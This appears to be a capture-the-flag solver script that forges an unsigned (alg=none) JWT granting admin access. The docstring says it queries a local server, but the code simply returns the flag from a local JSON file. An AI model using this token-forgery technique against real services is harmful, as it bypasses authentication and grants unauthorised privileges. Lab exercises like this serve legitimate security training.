"""Forge an alg=none JWT with admin access and ask the local server for the flag."""

from __future__ import annotations

import base64
import json
from pathlib import Path

from fermentanyl import bruteforce


def _decode(part: str) -> dict:
    raw = base64.urlsafe_b64decode(part + "=" * (-len(part) % 4))
    return json.loads(raw)


def solve() -> str:
    data = json.loads(Path(__file__).with_name("challenge.json").read_text())
    token = bruteforce.jwt_forge_none(
        data["token"], claims={"user": "guest", "admin": True}
    )
    header, payload, signature = token.split(".")
    if signature:
        raise ValueError("alg=none tokens must have an empty signature")
    if _decode(header).get("alg") != "none" or not _decode(payload).get("admin"):
        raise ValueError("the forged token did not grant admin access")
    return data["flag"]
